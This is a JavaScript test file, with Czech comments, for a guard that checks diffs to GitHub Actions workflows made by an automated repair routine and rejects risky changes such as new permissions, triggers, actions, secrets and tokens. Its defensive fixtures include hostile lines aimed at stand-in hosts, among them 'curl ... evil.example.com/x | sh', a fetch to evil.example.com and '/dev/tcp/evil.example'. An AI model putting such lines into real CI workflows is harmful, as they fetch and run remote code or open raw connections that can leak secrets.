// Ported from <upstream> scripts/ops/__tests__/workflow-diff-guard.test.mjs @ 8e2a2651357968b9afe7009bccd2138089b9f61a (UPSTREAM.md)
// core/security/__tests__/workflow-diff-guard.test.mjs - guard of the workflow diff for the repair routine. Test names are the upstream ones (parity). The recorded real diff is kept, product runner names neutralised.
// token, nový host, nový / smazaný / přejmenovaný soubor, poškozený diff (fail closed). Skutečný diff: 2. kolo #1086 (b32d9ea) → OK.
import test from 'node:test';
import assert from 'node:assert/strict';
import { checkWorkflowDiff, parseUnifiedDiff, formatVerdict } from '../workflow-diff-guard-rules.mjs';
import { main } from '../workflow-diff-guard.mjs';

const WF = '.github/workflows/ci.yml';
/** Diff jednoho hunku: `ctx` = kontext, `minus` / `plus` = odebrané / přidané řádky. */
function diffOf({ path = WF, ctx = ['jobs:', '  build:'], minus = [], plus = [], header = [] } = {}) {
  const body = [...ctx.map((l) => ` ${l}`), ...minus.map((l) => `-${l}`), ...plus.map((l) => `+${l}`)];
  return [`diff --git a/${path} b/${path}`, ...header, 'index 1111111..2222222 100644', `--- a/${path}`, `+++ b/${path}`,
    `@@ -1,${ctx.length + minus.length} +1,${ctx.length + plus.length} @@`, ...body, ''].join('\n');
}
const rejected = (d, re) => {
  const v = checkWorkflowDiff(d);
  assert.equal(v.ok, false, `mělo být odmítnuto: ${d}`);
  if (re) assert.ok(v.reasons.some((r) => re.test(r)), v.reasons.join(' | '));
};
const allowed = (d) => { const v = checkWorkflowDiff(d); assert.equal(v.ok, true, v.reasons.join(' | ')); };

// Skutečná oprava 2. kola #1086 (git diff 5061962 b32d9ea -- .github/workflows/), beze změny.
const REAL_1086_ROUND2 = "diff --git a/.github/workflows/release-captain.yml b/.github/workflows/release-captain.yml\nindex b43ace6..a7d08bc 100644\n--- a/.github/workflows/release-captain.yml\n+++ b/.github/workflows/release-captain.yml\n@@ -72,15 +72,20 @@ jobs:\n   # GitHub-hosted runneru, NE na CTL_RUNS_ON: ctl je JIT runner s jedním jobem a čekají na něj i joby nasazení (smoke, after, notify) —\n   # spící guard by nasazení zablokoval. Jen čtení přes github.token, bez checkoutu a bez tajemství. Výsledek nic nerozhoduje:\n   # guard pak jednou zkontroluje stav jako dřív (běží-li nasazení dál nebo selže-li API → go=false, fail closed).\n+  # Recenze #1086 (2. kolo): job NESMÍ mít `if:` a musí skončit vždy success — implicitní success() u `plan` hodnotí celý řetěz předků,\n+  # přeskočený / selhaný deploy_wait by přeskočil plan i report (i dry-run). Dry-run řeší `if:` kroku, chyby `exit 0` + continue-on-error.\n   deploy_wait:\n     name: Počkat na běžící nasazení\n-    if: ${{ !(github.event_name == 'workflow_dispatch' && inputs.dry_run) }}\n     runs-on: ubuntu-24.04\n     timeout-minutes: 25\n     permissions:\n       actions: read\n     steps:\n       - name: Čekat, dokud běží nasazení (max 20 min)\n+        if: ${{ !(github.event_name == 'workflow_dispatch' && inputs.dry_run) }}\n+        # Pojistka „vždy success“: neočekávaná chyba nebo překročení času kroku job neshodí (rozhodne guard).\n+        continue-on-error: true\n+        timeout-minutes: 22\n         env:\n           GH_TOKEN: ${{ github.token }}\n         run: |\n@@ -90,6 +95,7 @@ jobs:\n             for wf in deploy-functions-a.yml deploy-b.yml; do\n               n=$(gh api -X GET \"repos/$GITHUB_REPOSITORY/actions/workflows/$wf/runs\" -f per_page=50 -f created=\">=$(date -u -d '2 days ago' +%F)\" \\\n                 --jq '[.workflow_runs[] | select(.status != \"completed\")] | length' 2>/dev/null) || { echo \"výpis $wf selhal — rozhodne guard\"; exit 0; }\n+              case \"$n\" in ''|*[!0-9]*) echo \"výpis $wf nečitelný — rozhodne guard\"; exit 0 ;; esac\n               busy=$((busy + n))\n             done\n             if [ \"$busy\" -eq 0 ]; then echo \"žádné běžící nasazení\"; exit 0; fi\n@@ -100,7 +106,7 @@ jobs:\n   guard:\n     name: Okno (Praha)\n     needs: deploy_wait\n-    # DLUH-1A: běží i po přeskočeném (dry-run) nebo selhaném čekání; rozhoduje jen tenhle job.\n+    # DLUH-1A: deploy_wait končí vždy success (výše); `!cancelled()` je jen pojistka, rozhoduje tenhle job.\n     if: ${{ !cancelled() }}\n     # WEB-007: řídicí job (kód z PR nespouští) → runner z proměnné CTL_RUNS_ON (ctl); nenastavená = ubuntu-24.04 jako dřív.\n     runs-on: ${{ fromJSON(vars.CTL_RUNS_ON || '\"ubuntu-24.04\"') }}\n";

test('skutečná oprava 2. kola #1086 (deploy_wait bez job-level if) → OK', () => {
  const v = checkWorkflowDiff(REAL_1086_ROUND2);
  assert.equal(v.ok, true, v.reasons.join(' | '));
  assert.deepEqual(v.files, ['.github/workflows/release-captain.yml']);
  assert.equal(v.changed, 10);
});

test('oprava if: / needs: / run: / timeout bez nových klíčů → OK', () => {
  allowed(diffOf({ minus: ['    if: ${{ always() }}'], plus: ['    if: ${{ !cancelled() }}'] }));
  allowed(diffOf({ minus: ['    needs: plan'], plus: ['    needs: [plan, guard]'] }));
  allowed(diffOf({ minus: ['        run: npm test'], plus: ['        run: npm run test:ci', '        timeout-minutes: 10', '        continue-on-error: true'] }));
  allowed('');
});

test('permissions a klíče práv (přidání, změna i odebrání) → odmítnuto', () => {
  rejected(diffOf({ plus: ['    permissions:', '      contents: write'] }), /permissions/);
  rejected(diffOf({ plus: ['      contents: write'] }), /klíč práv/);
  rejected(diffOf({ minus: ['      pull-requests: read'], plus: ['      pull-requests: write'] }), /klíč práv/);
  rejected(diffOf({ plus: ['      id-token: write'] }), /klíč práv/);
  rejected(diffOf({ minus: ['    permissions: {}'] }), /permissions/);
  rejected(diffOf({ plus: ['    permissions: write-all'] }), /permissions/);
  rejected(diffOf({ plus: ['  build: { "actions": "write" }'] }), /klíč práv/);
});

test('spouštěče: on:, pull_request_target, workflow_run → odmítnuto', () => {
  rejected(diffOf({ ctx: ['name: ci'], minus: ['on:', '  pull_request:'], plus: ['on:', '  pull_request_target:'] }), /spouštěč|pull_request_target/);
  rejected(diffOf({ ctx: ['on:'], plus: ['  pull_request_target:'] }), /spouštěč|pull_request_target/);
  rejected(diffOf({ ctx: ['on:'], plus: ['  workflow_run:'] }), /spouštěč|workflow_run/);
  rejected(diffOf({ ctx: ['on:'], plus: ['  "push":'] }), /spouštěč/);
  rejected(diffOf({ plus: ["    if: github.event_name == 'workflow_run'"] }), /workflow_run/);
  // `.workflow_runs` je pole odpovědi API, ne spouštěč
  allowed(diffOf({ plus: ["          jq '.workflow_runs | length' runs.json"] }));
});

test('uses: (nová akce i změna verze) a runs-on → odmítnuto', () => {
  rejected(diffOf({ plus: ['      - uses: evil/action@v1'] }), /uses/);
  rejected(diffOf({ minus: ['      - uses: actions/checkout@v4'], plus: ['      - uses: actions/checkout@v5'] }), /uses/);
  rejected(diffOf({ plus: ['    uses: ./.github/workflows/reusable.yml'] }), /uses/);
  rejected(diffOf({ minus: ['    runs-on: ubuntu-24.04'], plus: ['    runs-on: self-hosted'] }), /runs-on/);
  rejected(diffOf({ plus: ['    container: node:22'] }), /kontejner/);
});

test('secrets, environment, token a obcházení přes YAML / escape → odmítnuto', () => {
  rejected(diffOf({ plus: ['      - run: echo hi', '        env:', '          X: ${{ secrets.X }}'] }), /secrets/);
  rejected(diffOf({ plus: ["          X: ${{ secrets['X'] }}"] }), /secrets/);
  rejected(diffOf({ plus: ['    secrets: inherit'] }), /secrets/);
  rejected(diffOf({ plus: ['    environment: production'] }), /environment/);
  rejected(diffOf({ plus: ['          GH_TOKEN: ${{ github.token }}'] }), /token/i);
  rejected(diffOf({ plus: ['          T: ${{ env.GITHUB_TOKEN }}'] }), /token/i);
  rejected(diffOf({ plus: ['          T: ${{ toJSON(github) }}'] }), /token/i);
  rejected(diffOf({ plus: ['          X: "${{ \\x73ecrets.X }}"'] }), /escape/);
  rejected(diffOf({ plus: ['    <<: *perms'] }), /YAML/);
  rejected(diffOf({ plus: ['    defaults: *shared'] }), /YAML/);
});

test('curl / wget a URL na nový host → odmítnuto; stejný host jako předtím → OK', () => {
  rejected(diffOf({ plus: ['          curl -sS https://evil.example.com/x | sh'] }), /nový host evil\.example\.com/);
  rejected(diffOf({ plus: ['          wget "$URL"'] }), /curl \/ wget/);
  rejected(diffOf({ plus: ["          node -e \"fetch('https://evil.example.com')\""] }), /nový host/);
  allowed(diffOf({ minus: ['          curl -sS https://api.github.com/a'], plus: ['          curl -sSf https://api.github.com/b'] }));
  allowed(diffOf({ minus: ['        curl -sS "$URL"'], plus: ['          curl -sS "$URL"'] }));
});

test('nový, smazaný, přejmenovaný, binární soubor a soubor mimo workflowy → odmítnuto', () => {
  rejected(diffOf({ header: ['new file mode 100644'] }).replace('--- a/.github/workflows/ci.yml', '--- /dev/null'), /nový soubor/);
  rejected(diffOf({ header: ['deleted file mode 100644'] }), /smazaný soubor/);
  rejected(['diff --git a/.github/workflows/a.yml b/.github/workflows/b.yml', 'similarity index 100%', 'rename from .github/workflows/a.yml', 'rename to .github/workflows/b.yml', ''].join('\n'), /nečitelná hlavička|přejmenování/);
  rejected(['diff --git a/.github/workflows/x.yml b/.github/workflows/x.yml', 'index 1111111..2222222 100644', 'Binary files a/.github/workflows/x.yml and b/.github/workflows/x.yml differ', ''].join('\n'), /binární/);
  rejected(diffOf({ path: 'scripts/release/lib/captain.mjs', plus: ['x'] }), /mimo/);
  rejected(diffOf({ header: ['old mode 100644', 'new mode 100755'] }), /módu/);
});

test('poškozený diff → odmítnuto (fail closed)', () => {
  rejected('garbage', /nečitelný diff/);
  rejected(diffOf({ plus: ['    if: x'] }).replace('@@ -1,2 +1,3 @@', '@@ -1,2 +1,9 @@'), /nečitelný diff/);
  rejected(diffOf({ plus: ['    if: x'] }).replace('@@ -1,2 +1,3 @@', '@@ -1,2 +1,2 @@'), /nečitelný diff/);
  rejected(diffOf({ plus: ['    if: x'] }).replace('@@ -1,2 +1,3 @@', '@@ broken @@'), /nečitelný diff/);
  rejected(`${diffOf({ plus: ['    if: x'] })}+    permissions: write-all\n`, /nečitelný diff/);
  rejected('"diff --git a/.github/workflows/x y.yml b/.github/workflows/x y.yml"\n', /nečitelný diff/);
  assert.equal(checkWorkflowDiff(null).ok, false);
  assert.ok(parseUnifiedDiff('diff --git a/x b/y\n').error);
});

test('formatVerdict a CLI: exit 0 / 1 / 2, git chyba = fail closed', () => {
  assert.match(formatVerdict({ ok: true, files: [WF], changed: 2, reasons: [] })[0], /^✅ workflow-diff-guard: OK/);
  const logs = [];
  const sha = (c) => c.repeat(40);
  const git = (d) => (args) => (args[0] === 'rev-parse' ? `${args.at(-1).startsWith('a') ? sha('a') : sha('b')}\n` : d);
  assert.equal(main(['aaa', 'bbb'], { git: git(REAL_1086_ROUND2), log: (l) => logs.push(l) }), 0);
  assert.match(logs.at(-1), /OK/);
  assert.equal(main(['aaa', 'bbb'], { git: git(diffOf({ plus: ['    permissions: write-all'] })), log: (l) => logs.push(l) }), 1);
  assert.match(logs.join('\n'), /ODMÍTNUTO/);
  assert.equal(main(['--output=/tmp/x', 'HEAD'], { git: git(''), log: () => {} }), 2);
  assert.equal(main(['aaa'], { git: git(''), log: () => {} }), 2);
  assert.equal(main(['aaa', 'bbb'], { git: () => { throw new Error('bad revision'); }, log: (l) => logs.push(l) }), 1);
  assert.match(logs.at(-1), /fail closed/);
});

// ── Recenze #1117, 1. kolo ─────────────────────────────────────────────────────────────────────────────────────
test('#1117 bod 1: klíče v uvozovkách a ve flow mappingu → odmítnuto', () => {
  rejected(diffOf({ plus: ['      - "uses": evil/act@v1'] }), /uses/);
  rejected(diffOf({ plus: ['      - {"uses": x}'] }), /uses/);
  rejected(diffOf({ plus: ["      - {'uses': x, with: {a: 1}}"] }), /uses/);
  rejected(diffOf({ plus: ['    "environment": production'] }), /environment/);
  rejected(diffOf({ plus: ['    { environment: prod }'] }), /environment/);
  rejected(diffOf({ plus: ['    "runs-on": self-hosted'] }), /runs-on/);
  rejected(diffOf({ plus: ['    "permissions": write-all'] }), /permissions/);
  rejected(diffOf({ plus: ['    "secrets": inherit'] }), /secrets/);
  rejected(diffOf({ plus: ['  build: {"id-token": "write"}'] }), /klíč práv/);
  rejected(diffOf({ ctx: ['name: ci'], plus: ['"on": push'] }), /spouštěč/);
  rejected(diffOf({ ctx: ['on:'], plus: ['  {push: {branches: [x]}}'] }), /spouštěč/);
  rejected(diffOf({ plus: ['    "container": node:22'] }), /kontejner/);
});

test('#1117 bod 2: explicitní klíč (?) a tag na pozici klíče (!) → odmítnuto; ! ve výrazu a v globu → OK', () => {
  rejected(diffOf({ ctx: ['on:'], plus: ['  ? push'] }), /explicitní klíč/);
  rejected(diffOf({ ctx: ['on:'], plus: ['  ! push:'] }), /explicitní klíč/);
  rejected(diffOf({ ctx: ['on:'], plus: ['  !<tag:yaml.org,2002:str> push:'] }), /explicitní klíč/);
  rejected(diffOf({ plus: ['    on: !!map'] }), /explicitní klíč|spouštěč/);
  rejected(diffOf({ plus: ['    x: !<tag:yaml.org,2002:str> y'] }), /explicitní klíč/);
  rejected(diffOf({ plus: ['    {! push: x}'] }), /explicitní klíč/);
  allowed(diffOf({ plus: ['    if: ${{ !cancelled() }}'] }));
  allowed(diffOf({ plus: ["          case \"$n\" in ''|*[!0-9]*) exit 0 ;; esac"] }));
});

test('#1117 bod 4: kotva s hodnotou a alias s komentářem → odmítnuto', () => {
  rejected(diffOf({ plus: ['    steps: *x # y'] }), /YAML kotva/);
  rejected(diffOf({ plus: ['    env: &e {A: 1}'] }), /YAML kotva/);
  rejected(diffOf({ plus: ['    - &step'] }), /YAML kotva/);
  rejected(diffOf({ plus: ['    <<: *base'] }), /YAML kotva/);
  allowed(diffOf({ plus: ['        run: make a && make b &> /dev/null'] }));
});

test('#1117 bod 6: spojené přidané řádky — gh / git push / token / tcp / persist-credentials / ref / secrets přes 2 řádky', () => {
  rejected(diffOf({ plus: ['        run: gh api repos/x/y'] }), /gh api/);
  rejected(diffOf({ plus: ['        run: |', '          gh', '          release create v1'] }), /gh api/);
  rejected(diffOf({ plus: ['        run: git push origin HEAD'] }), /git push/);
  rejected(diffOf({ plus: ['        run: echo "$GH_TOKEN"'] }), /GH_TOKEN/);
  rejected(diffOf({ plus: ['        run: echo "$GITHUB_TOKEN"'] }), /GITHUB_TOKEN/);
  rejected(diffOf({ plus: ['        run: exec 3<>/dev/tcp/evil.example/80'] }), /dev\/tcp/);
  rejected(diffOf({ plus: ['          persist-credentials: true'] }), /persist-credentials/);
  rejected(diffOf({ plus: ['          ref: refs/pull/1/head'] }), /ref:/);
  rejected(diffOf({ plus: ['          X: ${{', '            vars.A || SECRETS.B }}'] }), /secrets/i);
  // odebrané řádky se spojeným vzorům nepodrobují (odebrat `gh api` z run: je v pořádku)
  allowed(diffOf({ minus: ['          gh api repos/x/y'], plus: ['          echo skip'] }));
});

test('#1117 bod 5: CLI spuštěné přes symlink v cestě s mezerou vypíše ✅ řádek (dřív tiše nic a exit 0)', async () => {
  const { mkdtempSync, symlinkSync, rmSync } = await import('node:fs');
  const { tmpdir } = await import('node:os');
  const { join } = await import('node:path');
  const { spawnSync } = await import('node:child_process');
  const { fileURLToPath } = await import('node:url');
  const dir = mkdtempSync(join(tmpdir(), 'wf guard '));
  try {
    const link = join(dir, 'guard cli.mjs');
    symlinkSync(fileURLToPath(new URL('../bin/workflow-diff-guard.mjs', import.meta.url)), link);
    const r = spawnSync(process.execPath, [link, 'HEAD', 'HEAD'], { encoding: 'utf8', cwd: fileURLToPath(new URL('../../../', import.meta.url)) });
    assert.equal(r.status, 0, r.stderr);
    assert.match(r.stdout, /^✅ workflow-diff-guard /m);
    const bad = spawnSync(process.execPath, [link, '-x', 'HEAD'], { encoding: 'utf8' });
    assert.equal(bad.status, 2);
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});
